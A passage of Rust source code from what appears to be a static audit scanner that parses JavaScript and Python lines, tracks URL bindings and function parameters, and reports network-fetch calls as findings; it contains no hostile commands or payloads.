            } else if character == delimiter {
                quote = None;
            }
            continue;
        }
        if matches!(character, '\'' | '"' | '`') {
            quote = Some(character);
            output.push(character);
        } else if character == '/' && characters.peek() == Some(&'/') {
            break;
        } else if character == '/' && characters.peek() == Some(&'*') {
            characters.next();
            *in_block_comment = true;
        } else {
            output.push(character);
        }
    }
    output
}

fn is_bundled_javascript_source(source_file: &str, content: &str) -> bool {
    let path = source_file
        .rsplit_once(" (")
        .map_or(source_file, |(_, path)| path.trim_end_matches(')'));
    // A vendored package is the library code a bundler would put in `dist`.
    path.ends_with(".min.js")
        || path
            .split(['/', '\\'])
            .any(|component| matches!(component, "dist" | "node_modules"))
        || has_esbuild_bundle_prelude(content)
}

fn has_esbuild_bundle_prelude(content: &str) -> bool {
    let mut lexical_state = JavaScriptLexicalState::default();
    let mut common_js = false;
    let mut esm = false;
    let mut to_esm = false;
    for line in content.lines().take(200) {
        let code = javascript_code_without_comments_or_strings(line, &mut lexical_state);
        let code = code.trim_start();
        common_js |= code.starts_with("var __commonJS =");
        esm |= code.starts_with("var __esm =");
        to_esm |= code.starts_with("var __toESM =");
        if lexical_state.saw_template_literal || lexical_state.saw_ambiguous_block_slash {
            return false;
        }
        if common_js && esm && to_esm {
            return true;
        }
    }
    false
}

#[derive(Default)]
struct JavaScriptLexicalState {
    in_block_comment: bool,
    quote: Option<char>,
    escaped: bool,
    template_expression_depths: Vec<Option<usize>>,
    saw_template_literal: bool,
    brace_depth: usize,
    saw_ambiguous_block_slash: bool,
}

fn javascript_code_without_comments_or_strings(
    line: &str,
    state: &mut JavaScriptLexicalState,
) -> String {
    let mut code = String::with_capacity(line.len());
    let mut characters = line.chars().peekable();
    while let Some(character) = characters.next() {
        if state.in_block_comment {
            if character == '*' && characters.peek() == Some(&'/') {
                characters.next();
                state.in_block_comment = false;
            }
            continue;
        }
        if let Some(quote) = state.quote {
            if state.escaped {
                state.escaped = false;
            } else if character == '\\' {
                state.escaped = true;
            } else if character == quote {
                state.quote = None;
            }
            continue;
        }
        if state
            .template_expression_depths
            .last()
            .is_some_and(Option::is_none)
        {
            if state.escaped {
                state.escaped = false;
            } else if character == '\\' {
                state.escaped = true;
            } else if character == '`' {
                state.template_expression_depths.pop();
            } else if character == '$' && characters.peek() == Some(&'{') {
                characters.next();
                *state.template_expression_depths.last_mut().unwrap() = Some(1);
            }
            continue;
        }
        if character == '/' && characters.peek() == Some(&'/') {
            break;
        }
        if character == '/' && characters.peek() == Some(&'*') {
            characters.next();
            state.in_block_comment = true;
        } else if character == '/' && state.brace_depth > 0 {
            state.saw_ambiguous_block_slash = true;
        } else if matches!(character, '\'' | '"') {
            state.quote = Some(character);
        } else if character == '`' {
            state.saw_template_literal = true;
            state.template_expression_depths.push(None);
        } else if let Some(expression) = state.template_expression_depths.last_mut() {
            let depth = (*expression).expect("template expressions have a brace depth");
            match character {
                '{' => *expression = Some(depth + 1),
                '}' if depth == 1 => *expression = None,
                '}' => *expression = Some(depth - 1),
                _ => {}
            }
        } else if character == '{' {
            state.brace_depth += 1;
        } else if character == '}' {
            state.brace_depth = state.brace_depth.saturating_sub(1);
        } else if state.brace_depth == 0 {
            code.push(character);
        }
    }
    state.escaped = false;
    code
}

pub(crate) fn scan_py_content(
    content: &str,
    source_file: &str,
    action_name: &str,
    collector: &mut AuditCollector,
    config: &Config,
) {
    let findings_before = collector.findings.len();
    let mut bindings = HashMap::new();
    let mut pending_sink: Option<(String, usize, HashMap<String, String>)> = None;
    let mut parameter_scopes: Vec<(usize, HashSet<String>)> = Vec::new();
    let mut pending_parameter_signature: Option<(String, usize)> = None;
    for (i, line) in content.lines().enumerate() {
        let line_num = i + 1;
        let code = python_line_without_comment(line);
        let indentation = python_indentation(line);
        if !code.trim().is_empty() {
            parameter_scopes.retain(|(scope_indentation, _)| indentation > *scope_indentation);
        }

        let mut line_parameter_names = HashSet::new();
        let mut completed_parameter_scope = None;
        if let Some((mut signature, signature_indentation)) = pending_parameter_signature.take() {
            if code.trim().is_empty() {
                pending_parameter_signature = Some((signature, signature_indentation));
            } else {
                signature.push(' ');
                signature.push_str(code.trim());
                if let Some(names) = python_function_parameter_names(&signature) {
                    line_parameter_names.extend(names.iter().cloned());
                    completed_parameter_scope = Some((signature_indentation, names));
                } else {
                    pending_parameter_signature = Some((signature, signature_indentation));
                }
            }
        } else if python_function_signature_starts(&code) {
            if let Some(names) = python_function_parameter_names(&code) {
                line_parameter_names.extend(names.iter().cloned());
                completed_parameter_scope = Some((indentation, names));
            } else {
                pending_parameter_signature = Some((code.clone(), indentation));
            }
        }

        if let Some((prefix, pending_line, pending_bindings)) = pending_sink.take() {
            if code.trim().is_empty() {
                pending_sink = Some((prefix, pending_line, pending_bindings));
            } else {
                let joined = format!("{prefix}{}", code.trim_start());
                if sink_waits_for_argument(&joined, PY_SINK_MARKERS) {
                    pending_sink = Some((joined, pending_line, pending_bindings));
                    check_python_line(&code, line_num, source_file, action_name, collector, config);
                    continue;
                }
                scan_indirect_url_sink(
                    &joined,
                    pending_line,
                    source_file,
                    action_name,
                    collector,
                    config,
                    &pending_bindings,
                    PY_SINK_MARKERS,
                    &PY_URL_PATTERNS,
                    audit_patterns::Category::PythonFetch,
                    "Python",
                    true,
                );
                let before = collector.findings.len();
                check_patterns(
                    &PY_PATTERNS,
                    &joined,
                    source_file,
                    pending_line,
                    action_name,
                    collector,
                );
                if collector.findings.len() == before {
                    check_url_patterns(
                        &PY_URL_PATTERNS,
                        &joined,
                        source_file,
                        pending_line,
                        action_name,
                        collector,
                        config,
                        before,
                    );
                }
            }
        }
        for segment in code_segments(&code) {
            update_literal_url_binding(segment, &mut bindings);
            let mut scoped_bindings = bindings.clone();
            for (_, names) in &parameter_scopes {
                for name in names {
                    scoped_bindings.remove(name);
                }
            }
            for name in &line_parameter_names {
                scoped_bindings.remove(name);
            }
            if sink_waits_for_argument(segment, PY_SINK_MARKERS) {
                pending_sink = Some((segment.to_string(), line_num, scoped_bindings));
                continue;
            }
            scan_indirect_url_sink(
                segment,
                line_num,
                source_file,
                action_name,
                collector,
                config,
                &scoped_bindings,
                PY_SINK_MARKERS,
                &PY_URL_PATTERNS,
                audit_patterns::Category::PythonFetch,
                "Python",
                true,
            );
        }

        if let Some(scope) = completed_parameter_scope {
            parameter_scopes.push(scope);
        }

        check_python_line(&code, line_num, source_file, action_name, collector, config);
    }

    if let Some((pending, pending_line, pending_bindings)) = pending_sink {
        scan_indirect_url_sink(
            &pending,
            pending_line,
            source_file,
            action_name,
            collector,
            config,
            &pending_bindings,
            PY_SINK_MARKERS,
            &PY_URL_PATTERNS,
            audit_patterns::Category::PythonFetch,
            "Python",
            true,
        );
    }
    let reading = source_fetches(&PYTHON_FETCHES, source_file, content, collector);
    if let Some(fetches) = reading.as_deref().and_then(Reading::fetches) {
        report_fetch_calls(
            &PYTHON_FETCHES,
            fetches,
            content,
            source_file,
            action_name,
            collector,
            config,
            findings_before,
            true,
        );
    }
}

fn check_python_line(
    code: &str,
    line_num: usize,
    source_file: &str,
    action_name: &str,
    collector: &mut AuditCollector,
    config: &Config,
) {
    let before = collector.findings.len();
    check_patterns(
        &PY_PATTERNS,
        code,
        source_file,
        line_num,
        action_name,
        collector,
    );
    check_url_patterns(
        &PY_URL_PATTERNS,
        code,
        source_file,
        line_num,
        action_name,
        collector,
        config,
        before,
    );
}

pub(crate) fn python_line_without_comment(line: &str) -> String {
    let mut output = String::with_capacity(line.len());
    let mut quote = None;
    let mut escaped = false;
    for character in line.chars() {
        if escaped {
            output.push(character);
            escaped = false;
        } else if character == '\\' && quote.is_some() {
            output.push(character);
            escaped = true;
        } else if quote == Some(character) {
            output.push(character);
            quote = None;
        } else if quote.is_some() {
            output.push(character);
        } else if matches!(character, '\'' | '"') {
            output.push(character);
            quote = Some(character);
        } else if character == '#' {
            break;
        } else {
            output.push(character);
        }
    }
    output
}

fn python_indentation(line: &str) -> usize {
    line.chars()
        .take_while(|character| matches!(character, ' ' | '\t'))
        .map(|character| if character == '\t' { 4 } else { 1 })
        .sum()
}

fn python_function_signature_starts(line: &str) -> bool {
    let line = line.trim_start();
    let line = line.strip_prefix("async ").unwrap_or(line);
    line.strip_prefix("def ")
        .is_some_and(|signature| signature.contains('('))
}

fn python_function_parameter_names(signature: &str) -> Option<HashSet<String>> {
    let signature = signature.trim_start();
    let signature = signature.strip_prefix("async ").unwrap_or(signature);
    let signature = signature.strip_prefix("def ")?;
    let open = signature.find('(')?;
    let close = matching_closing_parenthesis(signature, open)?;
    if !signature[close + 1..].contains(':') {
        return None;
    }

    let mut names = HashSet::new();
    for parameter in top_level_comma_segments(&signature[open + 1..close]) {
        let parameter = top_level_split_once(parameter, '=')
            .map_or(parameter, |(name, _)| name)
            .trim();
        let parameter = top_level_split_once(parameter, ':')
            .map_or(parameter, |(name, _)| name)
            .trim_start_matches('*')
            .trim();
        if !parameter.is_empty()
            && parameter != "/"
            && parameter.chars().enumerate().all(|(index, character)| {
                character == '_'
                    || character.is_ascii_alphanumeric()
                        && (index > 0 || !character.is_ascii_digit())
            })
        {
            names.insert(parameter.to_string());
        }
    }
    Some(names)
}

fn matching_closing_parenthesis(value: &str, open: usize) -> Option<usize> {
    let mut depth = 1usize;
    let mut quote = None;
    let mut escaped = false;
    for (relative, character) in value[open + 1..].char_indices() {
        if escaped {
            escaped = false;
        } else if quote.is_some() && character == '\\' {
            escaped = true;
        } else if matches!(character, '\'' | '"') {
            quote = if quote == Some(character) {
                None
            } else {
                quote.or(Some(character))
            };
        } else if quote.is_none() {
            match character {
                '(' => depth += 1,
                ')' => {
                    depth -= 1;
                    if depth == 0 {
                        return Some(open + 1 + relative);
                    }
                }
                _ => {}
            }
        }
    }
    None
}

fn update_literal_url_binding(line: &str, bindings: &mut HashMap<String, String>) {
    let Some((last, _)) = line
        .match_indices('=')
        .take_while(|(index, _)| !line[index + 1..].starts_with(['=', '>']))
        .last()
    else {
        return;
    };
    let mut right_start = last + 1;
    for left in line[..last].rsplit('=') {
        let right = &line[right_start..];
        right_start -= left.len() + 1;
        update_single_literal_url_binding(left, right, bindings);
    }
}

fn update_single_literal_url_binding(
    left: &str,
    right: &str,
    bindings: &mut HashMap<String, String>,
) {
    let left = left.trim_end();
    let compound_operator = [
        ">>>", "??", "&&", "||", "**", "//", "<<", ">>", "+", "-", "*", "/", "%", "&", "|", "^",
    ]
    .into_iter()
    .find(|operator| left.ends_with(operator));
    let assignment_left = compound_operator.map_or(left, |operator| {
        left.strip_suffix(operator).unwrap_or(left).trim_end()
    });
    let name = assignment_left
        .split_whitespace()
        .last()
        .unwrap_or_default()
        .trim();
    if name.is_empty()
        || !name.chars().enumerate().all(|(index, c)| {
            c == '_' || c == '$' || c.is_ascii_alphanumeric() && (index > 0 || !c.is_ascii_digit())
        })
    {
        return;
    }

    bindings.remove(name);
    if compound_operator.is_some() {
        return;
    }

    let right = right.trim();
    let replacement = exact_static_url(right)
        .or_else(|| exact_identifier(right).and_then(|source| bindings.get(source).cloned()));

    if let Some(value) = replacement {
        bindings.insert(name.to_string(), value);
    }
}

fn top_level_comma_segments(line: &str) -> Vec<&str> {
    let mut segments = Vec::new();
    let mut start = 0;
    let mut quote = None;
    let mut escaped = false;
    let mut depth = 0usize;
    for (index, character) in line.char_indices() {
        if escaped {
            escaped = false;
        } else if character == '\\' && quote.is_some() {
            escaped = true;
        } else if matches!(character, '\'' | '"' | '`') {
            quote = if quote == Some(character) {
                None
            } else if quote.is_none() {
                Some(character)
            } else {
                quote
            };
        } else if quote.is_none() {
            match character {
                '(' | '[' | '{' => depth += 1,
                ')' | ']' | '}' => depth = depth.saturating_sub(1),
                ',' if depth == 0 => {
                    let segment = line[start..index].trim();
                    if !segment.is_empty() {
                        segments.push(segment);
                    }
                    start = index + 1;
                }
                _ => {}
            }
        }
    }
    let segment = line[start..].trim();
    if !segment.is_empty() {
        segments.push(segment);
    }
    segments
}

fn invalidate_javascript_parameter_bindings(line: &str, bindings: &mut HashMap<String, String>) {
    for name in javascript_parameter_names(line) {
        bindings.remove(&name);
    }
    if let Some(arrow) = line.find("=>") {
        let before = line[..arrow].trim_end();
        if let Some(close) = before.strip_suffix(')')
            && let Some(open) = close.rfind('(')
        {
            remove_parameter_bindings(&close[open + 1..], bindings);
        } else if let Some(name) = before
            .split(|character: char| {
                !character.is_ascii_alphanumeric() && character != '_' && character != '$'
            })
            .next_back()
        {
            bindings.remove(name);
        }
    }

    let mut search = 0;
    while let Some(relative) = line[search..].find("function") {
        let function = search + relative;
        let end = function + "function".len();
        let before = line[..function].chars().next_back();
        let after = line[end..].chars().next();
        search = end;
        if before.is_some_and(is_javascript_identifier_character)
            || after.is_some_and(is_javascript_identifier_character)
        {
            continue;
        }
        let remaining = &line[end..];
        let Some(open) = remaining.find('(') else {
            break;
        };
        let Some(close) = remaining[open + 1..].find(')') else {
            break;
        };
        remove_parameter_bindings(&remaining[open + 1..open + 1 + close], bindings);
        search = end + open + 1 + close + 1;
    }
}

fn is_javascript_identifier_character(character: char) -> bool {
    character == '_' || character == '$' || character.is_ascii_alphanumeric()
}

fn javascript_indentation(line: &str) -> usize {
    line.chars()
        .take_while(|character| matches!(character, ' ' | '\t'))
        .map(|character| if character == '\t' { 4 } else { 1 })
        .sum()
}

fn javascript_unbraced_arrow_parameter_names(line: &str) -> Option<HashSet<String>> {
    let quotes = JavaScriptQuoteIndex::new(line);
    let (arrow, _) = line
        .match_indices("=>")
        .filter(|(index, _)| !quotes.is_quoted(*index))
        .last()?;
    if !line[arrow + 2..].trim().is_empty() {
        return None;
    }

    let mut names = javascript_parameter_names(line);
    if names.is_empty() {
        let name = line[..arrow]
            .trim_end()
            .split(|character: char| !is_javascript_identifier_character(character))
            .next_back()
            .unwrap_or_default();
        if !name.is_empty() && !name.as_bytes()[0].is_ascii_digit() {
            names.insert(name.to_string());
        }
    }
    (!names.is_empty()).then_some(names)
}

fn advance_javascript_arrow_scopes(scopes: &mut [JavaScriptArrowScope], line: &str) {
    for scope in scopes {
        scope.delimiter_depth = javascript_delimiter_depth_after(line, scope.delimiter_depth);
    }
}

fn javascript_delimiter_depth_after(line: &str, initial_depth: usize) -> usize {
    let mut depth = initial_depth;
    let mut quote = None;
    let mut escaped = false;
    for character in line.chars() {
        if escaped {
            escaped = false;
        } else if quote.is_some() && character == '\\' {
            escaped = true;
        } else if matches!(character, '\'' | '"' | '`') {
            quote = if quote == Some(character) {
                None
            } else {
                quote.or(Some(character))
            };
        } else if quote.is_none() {
            match character {
                '(' | '[' | '{' => depth += 1,
                ')' | ']' | '}' => depth = depth.saturating_sub(1),
                _ => {}
            }
        }
    }
    depth
}

fn remove_parameter_bindings(parameters: &str, bindings: &mut HashMap<String, String>) {
    for name in javascript_bound_parameter_names(parameters) {
        bindings.remove(&name);
    }
}

fn javascript_bound_parameter_names(parameters: &str) -> HashSet<String> {
    let mut names = HashSet::new();
    let delimiters = JavaScriptDelimiterIndex::new(parameters);
    for parameter in delimiters.comma_segments(parameters) {
        collect_javascript_binding_pattern(parameter, &delimiters, &mut names);
    }
    names
}

fn collect_javascript_binding_pattern<'a>(
    pattern: &'a str,
    delimiters: &JavaScriptDelimiterIndex<'a>,
    names: &mut HashSet<String>,
) {
    let mut pending = vec![pattern];
    while let Some(pattern) = pending.pop() {
        let pattern = delimiters
            .split_once(pattern, '=')
            .map_or(pattern, |(binding, _)| binding)
            .trim();
        let pattern = pattern.strip_prefix("...").unwrap_or(pattern).trim();
        let pattern = delimiters
            .split_once(pattern, ':')
            .map_or(pattern, |(binding, _)| binding)
            .trim();
        if pattern.starts_with('{') && pattern.ends_with('}') {
            for property in delimiters.comma_segments(&pattern[1..pattern.len() - 1]) {
                pending.push(
                    delimiters
                        .split_once(property, ':')
                        .map_or(property, |(_, binding)| binding),
                );
            }
            continue;
        }
        if pattern.starts_with('[') && pattern.ends_with(']') {
            pending.extend(delimiters.comma_segments(&pattern[1..pattern.len() - 1]));
            continue;
        }
        if let Some(name) = pattern
            .split(|character: char| !is_javascript_identifier_character(character))
            .rfind(|name| {
                !name.is_empty()
                    && !name.as_bytes()[0].is_ascii_digit()
                    && !matches!(*name, "public" | "private" | "protected" | "readonly")
            })
        {
            names.insert(name.to_string());
        }
    }
}

struct JavaScriptDelimiterSpan {
    start: usize,
    after: usize,
    after_parenthesis: usize,
    character: char,
}

// These helpers historically treat template strings as opaque and count mixed
// delimiters by depth. Keep that grammar separate from the interpolation-aware
// quote index, while allowing nested callers to skip an already-scanned span.
pub(crate) struct JavaScriptDelimiterIndex<'a> {
    source: &'a str,
    spans: Vec<JavaScriptDelimiterSpan>,
}

impl<'a> JavaScriptDelimiterIndex<'a> {
    pub(crate) fn new(source: &'a str) -> Self {
        let mut spans: Vec<_> = source
            .char_indices()
            .filter(|(_, character)| {
                matches!(
                    character,
                    '\'' | '"' | '`' | '\\' | '(' | '[' | '{' | ')' | ']' | '}'
                )
            })
            .map(|(start, character)| JavaScriptDelimiterSpan {
                start,
                character,
                after: 0,
                after_parenthesis: 0,
            })
            .collect();
        let mut following_groups = vec![None; spans.len()];
        let mut following_parentheses = vec![None; spans.len()];
        let mut next_group = None;
        let mut next_parenthesis = None;
        let mut next_quotes = [None; 3];
        let mut after_next_quotes = next_quotes;
        // Index each possible local starting point, including calls inside a
        // template interpolation. A whole-file quote state would hide those.
        for index in (0..spans.len()).rev() {
            following_groups[index] = next_group;
            following_parentheses[index] = next_parenthesis;
            let following_quotes = next_quotes;
            let character = spans[index].character;
            if let Some(quote) = ['\'', '"', '`']
                .iter()
                .position(|&quote| quote == character)
            {
                let closing: Option<usize> = next_quotes[quote];
                spans[index].after = closing.map_or(0, |closing| spans[closing].start + 1);
                next_group = closing.and_then(|closing| following_groups[closing]);
                next_parenthesis = closing.and_then(|closing| following_parentheses[closing]);
                next_quotes[quote] = Some(index);
            } else if matches!(character, '(' | '[' | '{') {
                spans[index].after =
                    next_group.map_or(0, |closing: usize| spans[closing].start + 1);
                next_group = next_group.and_then(|closing| following_groups[closing]);
                if character == '(' {
                    spans[index].after_parenthesis =
                        next_parenthesis.map_or(0, |closing: usize| spans[closing].start + 1);
                    next_parenthesis =
                        next_parenthesis.and_then(|closing| following_parentheses[closing]);
                }
            } else if matches!(character, ')' | ']' | '}') {
                next_group = Some(index);
                if character == ')' {
                    next_parenthesis = Some(index);
                }
            } else if character == '\\'
                && spans
                    .get(index + 1)
                    .is_some_and(|next| next.start == spans[index].start + 1)
            {
                next_quotes = after_next_quotes;
            }
            after_next_quotes = following_quotes;
        }
        Self { source, spans }
    }

    fn offset(&self, value: &str) -> usize {
        let offset = value.as_ptr() as usize - self.source.as_ptr() as usize;
        assert!(offset <= self.source.len() && value.len() <= self.source.len() - offset);
        offset
    }

    fn split_once(&self, value: &'a str, needle: char) -> Option<(&'a str, &'a str)> {
        let start = self.offset(value);
        let end = start + value.len();
        let mut position = start;
        let mut span_index = self.spans.partition_point(|span| span.start < position);
        while position < end {
            if let Some(span) = self.spans.get(span_index)
                && span.start == position
            {
                span_index += 1;
                if matches!(span.character, '\'' | '"' | '`' | '(' | '[' | '{') {
                    position = if span.after == 0 {
                        end
                    } else {
                        span.after.min(end)
                    };
                    span_index = self.spans.partition_point(|span| span.start < position);
                    continue;
                }
            }
            let character = self.source[position..].chars().next()?;
            if character == needle {
                return Some((
                    &value[..position - start],
                    &value[position - start + character.len_utf8()..],
                ));
            }
            position += character.len_utf8();
        }
        None
    }

    pub(crate) fn arguments(&self, mut value: &'a str) -> Vec<&'a str> {
        let mut arguments = Vec::new();
        while let Some((argument, rest)) = self.split_once(value, ',') {
            arguments.push(argument.trim());
            value = rest;
        }
        if !value.trim().is_empty() {
            arguments.push(value.trim());
        }
        arguments
    }

    fn comma_segments(&self, value: &'a str) -> Vec<&'a str> {
        self.arguments(value)
            .into_iter()
            .filter(|value| !value.is_empty())
            .collect()
    }

    /// The leading expression of `value`: up to its first top-level `;`,
    /// `,`, line break, or unmatched closing delimiter.
    pub(crate) fn leading_expression(&self, value: &'a str) -> &'a str {
        let start = self.offset(value);
        let end = start + value.len();
        let mut position = start;
        let mut span_index = self.spans.partition_point(|span| span.start < position);
        while position < end {
            if let Some(span) = self.spans.get(span_index)
                && span.start == position
            {
                span_index += 1;
                if matches!(span.character, '\'' | '"' | '`' | '(' | '[' | '{') {
                    position = if span.after == 0 {
                        end
                    } else {
                        span.after.min(end)
                    };
                    span_index = self.spans.partition_point(|span| span.start < position);
                    continue;
                }
            }
            let Some(character) = self.source[position..].chars().next() else {
                break;
            };
            if matches!(character, ';' | ',' | '\n' | ')' | ']' | '}') {
                return &value[..position - start];
            }
            position += character.len_utf8();
        }
        &value[..position.min(end) - start]
    }

    pub(crate) fn call_parts(&self, value: &'a str) -> Option<(&'a str, &'a str)> {
        let value = value.trim_start();
        value.strip_prefix('(')?;
        let start = self.offset(value);
        let index = self
            .spans
            .binary_search_by_key(&start, |span| span.start)
            .ok()?;
        let after = self.spans[index].after_parenthesis;
        if after == 0 || after > start + value.len() {
            return None;
        }
        Some((&value[1..after - start - 1], &value[after - start..]))
    }
}

fn top_level_split_once(value: &str, needle: char) -> Option<(&str, &str)> {
    let mut quote = None;
    let mut escaped = false;
    let mut depth = 0usize;
    for (index, character) in value.char_indices() {
        if escaped {
            escaped = false;
        } else if quote.is_some() && character == '\\' {
            escaped = true;
        } else if matches!(character, '\'' | '"' | '`') {
            quote = if quote == Some(character) {
                None
            } else {
                quote.or(Some(character))
            };
        } else if quote.is_none() {
            match character {
                '(' | '[' | '{' => depth += 1,
                ')' | ']' | '}' => depth = depth.saturating_sub(1),
                _ if character == needle && depth == 0 => {
                    return Some((&value[..index], &value[index + character.len_utf8()..]));
                }
                _ => {}
            }
        }
    }
    None
}

fn javascript_parameter_names(line: &str) -> HashSet<String> {
    let mut names = HashSet::new();
    let bytes = line.as_bytes();
    let mut open = 0usize;
    let mut quote = None;
    let mut escaped = false;
    while open < bytes.len() {
        let character = bytes[open];
        if escaped {
            escaped = false;
            open += 1;
            continue;
        }
        if quote.is_some() && character == b'\\' {
            escaped = true;
            open += 1;
            continue;
        }
        if matches!(character, b'\'' | b'"' | b'`') {
            quote = if quote == Some(character) {
                None
            } else {
                quote.or(Some(character))
            };
            open += 1;
            continue;
        }
        if character != b'(' || quote.is_some() {
            open += 1;
            continue;
        }
        let mut depth = 1usize;
        let mut close = open + 1;
        let mut inner_quote = None;
        let mut inner_escaped = false;
        while close < bytes.len() && depth > 0 {
            let inner = bytes[close];
            if inner_escaped {
                inner_escaped = false;
            } else if inner_quote.is_some() && inner == b'\\' {
                inner_escaped = true;
            } else if matches!(inner, b'\'' | b'"' | b'`') {
                inner_quote = if inner_quote == Some(inner) {
                    None
                } else {
                    inner_quote.or(Some(inner))
                };
            } else if inner_quote.is_none() {
                match inner {
                    b'(' => depth += 1,
                    b')' => depth -= 1,
                    _ => {}
                }
            }
            close += 1;
        }
        if depth != 0 {
            break;
        }
        let trailing = line[close..].trim_start();
        if !(trailing.starts_with('{') || trailing.starts_with("=>")) {
            open = close;
            continue;
        }
        let prefix = line[..open].trim_end();
        let introducer = prefix
            .split(|character: char| !is_javascript_identifier_character(character))
            .next_back()
            .unwrap_or_default();
        if matches!(introducer, "if" | "for" | "while" | "switch" | "with") {
            open = close;
            continue;
        }
        names.extend(javascript_bound_parameter_names(&line[open + 1..close - 1]));
        open = close;
    }
    names
}

fn javascript_parameter_signature_may_continue(line: &str) -> bool {
    let trimmed = line.trim_end();
    if !trimmed.ends_with('(') {
        return false;
    }
    let prefix = trimmed[..trimmed.len() - 1].trim_end();
    prefix.contains("function")
        || prefix.ends_with('=')
        || prefix
            .chars()
            .next_back()
            .is_some_and(is_javascript_identifier_character)
}

fn javascript_parameter_signature_complete(line: &str) -> bool {
    !javascript_parameter_names(line).is_empty()
        || line.contains(')') && (line.contains("=>") || line.contains('{'))
}

fn javascript_parameter_list_trailing(line: &str) -> Option<&str> {
    let bytes = line.as_bytes();
    let open = bytes.iter().position(|character| *character == b'(')?;
    let mut depth = 1usize;
    let mut quote = None;
    let mut escaped = false;
    for index in open + 1..bytes.len() {
        let character = bytes[index];
        if escaped {
            escaped = false;
        } else if quote.is_some() && character == b'\\' {
            escaped = true;
        } else if matches!(character, b'\'' | b'"' | b'`') {
            quote = if quote == Some(character) {
                None
            } else {
                quote.or(Some(character))
            };
        } else if quote.is_none() {
            match character {
                b'(' => depth += 1,
                b')' => {
                    depth -= 1;
                    if depth == 0 {
                        return Some(&line[index + 1..]);
                    }
                }
                _ => {}
            }
        }
    }
    None
}

fn javascript_brace_depth_after(line: &str, initial_depth: usize) -> usize {
    let mut depth = initial_depth;
    let mut quote = None;
    let mut escaped = false;
    for character in line.chars() {
        if escaped {
            escaped = false;
            continue;
        }
        if quote.is_some() && character == '\\' {
            escaped = true;
            continue;
        }
        if matches!(character, '\'' | '"' | '`') {
            quote = if quote == Some(character) {
                None
            } else {
                quote.or(Some(character))
            };
            continue;
        }
        if quote.is_some() {
            continue;
        }
        match character {
            '{' => depth += 1,
            '}' => depth = depth.saturating_sub(1),
            _ => {}
        }
    }
    depth
}

fn code_segments(line: &str) -> Vec<&str> {
    let mut segments = Vec::new();
    let mut start = 0;
    let mut quote = None;
    let mut escaped = false;
    for (index, character) in line.char_indices() {
        if escaped {
            escaped = false;
        } else if character == '\\' && quote.is_some() {
            escaped = true;
        } else if matches!(character, '\'' | '"' | '`') {
            quote = if quote == Some(character) {
                None
            } else if quote.is_none() {
                Some(character)
            } else {
                quote
            };
        } else if character == ';' && quote.is_none() {
            let segment = line[start..index].trim();
            if !segment.is_empty() {
                segments.push(segment);
            }
            start = index + 1;
        }
    }
    let segment = line[start..].trim();
    if !segment.is_empty() {
        segments.push(segment);
    }
    segments
}

fn exact_static_url(value: &str) -> Option<String> {
    let quote = value
        .chars()
        .next()
        .filter(|c| matches!(c, '\'' | '"' | '`'))?;
    let body = &value[quote.len_utf8()..];
    let end = closing_quote(body, quote)?;
    let literal = &body[..end];
    let trailing = body[end + quote.len_utf8()..].trim_start();
    if !trailing_is_comment(trailing) || literal.contains("${") {
        return None;
    }
    let decoded = decode_javascript_url_literal(literal)?;
    audit_patterns::is_http_url(&decoded).then_some(decoded)
}

fn decode_javascript_url_literal(literal: &str) -> Option<String> {
    let mut decoded = String::with_capacity(literal.len());
    let mut chars = literal.chars();
    while let Some(character) = chars.next() {
        if character != '\\' {
            decoded.push(character);
            continue;
        }
        let escaped = chars.next()?;
        match escaped {
            'x' => {
                let digits: String = chars.by_ref().take(2).collect();
                if digits.len() != 2 {
                    return None;
                }
                decoded.push(char::from(u8::from_str_radix(&digits, 16).ok()?));
            }
            'u' => {
                let digits = if chars.clone().next() == Some('{') {
                    chars.next();
                    let mut digits = String::new();
                    loop {
                        let character = chars.next()?;
                        if character == '}' {
                            break;
                        }
                        if digits.len() == 6 || !character.is_ascii_hexdigit() {
                            return None;
                        }
                        digits.push(character);
                    }
                    if digits.is_empty() {
                        return None;
                    }
                    digits
                } else {
                    let digits: String = chars.by_ref().take(4).collect();
                    if digits.len() != 4 {
                        return None;
                    }
                    digits
                };
                decoded.push(char::from_u32(u32::from_str_radix(&digits, 16).ok()?)?);
            }
            '\\' | '/' | '\'' | '"' | '`' => decoded.push(escaped),
            'n' => decoded.push('\n'),
            'r' => decoded.push('\r'),
            't' => decoded.push('\t'),
            'b' => decoded.push('\u{0008}'),
            'f' => decoded.push('\u{000c}'),
            'v' => decoded.push('\u{000b}'),
            '0' => decoded.push('\0'),
            '\n' | '\r' => {}
            other => decoded.push(other),
        }
    }
    Some(decoded)
}

fn exact_identifier(value: &str) -> Option<&str> {
    let end = value
        .find(|c: char| c != '_' && c != '$' && !c.is_ascii_alphanumeric())
        .unwrap_or(value.len());
    let identifier = &value[..end];
    if identifier.is_empty()
        || identifier.as_bytes()[0].is_ascii_digit()
        || !trailing_is_comment(value[end..].trim_start())
    {
        return None;
    }
    Some(identifier)
}

fn trailing_is_comment(value: &str) -> bool {
    value.is_empty() || value.starts_with("//") || value.starts_with('#')
}

fn closing_quote(value: &str, quote: char) -> Option<usize> {
    let mut escaped = false;
    for (index, character) in value.char_indices() {
        if escaped {
            escaped = false;
        } else if character == '\\' {
            escaped = true;
        } else if character == quote {
            return Some(index);
        }
    }
    None
}

#[allow(clippy::too_many_arguments)]
fn scan_indirect_url_sink(
    line: &str,
    line_num: usize,
    source_file: &str,
    action_name: &str,
    collector: &mut AuditCollector,
    config: &Config,
    bindings: &HashMap<String, String>,
    markers: &[&str],
    patterns: &[Pattern],
    category: audit_patterns::Category,
    language: &str,
    report_unresolved: bool,
) {
    let quotes = JavaScriptQuoteIndex::new(line);
    let quotes = &quotes;
    let mut sinks: Vec<(usize, usize)> = markers
        .iter()
        .flat_map(|marker| {
            line.match_indices(marker).filter_map(move |(index, _)| {
                sink_argument_start(line, marker, index, quotes).map(|start| (index, start))
            })
        })
        .collect();
    sinks.sort_unstable_by_key(|(index, _)| *index);

    for (sink_index, start) in sinks {
        let argument = line[start..]
            .trim_start_matches(|character: char| character.is_whitespace() || character == '(');
        if let Some(url) = static_concatenated_sink_url(argument) {
            if audit_patterns::is_http_url(&url) {
                let synthetic = if language == "Python" {
                    format!("requests.get(\"{url}\")")
                } else {
                    format!("fetch(\"{url}\")")
                };
                let before = collector.findings.len();
                match language {
                    "JavaScript" => check_patterns(
                        &JS_PATTERNS,
                        &synthetic,
                        source_file,
                        line_num,
                        action_name,
                        collector,
                    ),
                    "Python" => check_patterns(
                        &PY_PATTERNS,
                        &synthetic,
                        source_file,
                        line_num,
                        action_name,
                        collector,
                    ),
                    _ => {}
                }
                if collector.findings.len() == before {
                    check_url_patterns(
                        patterns,
                        &synthetic,
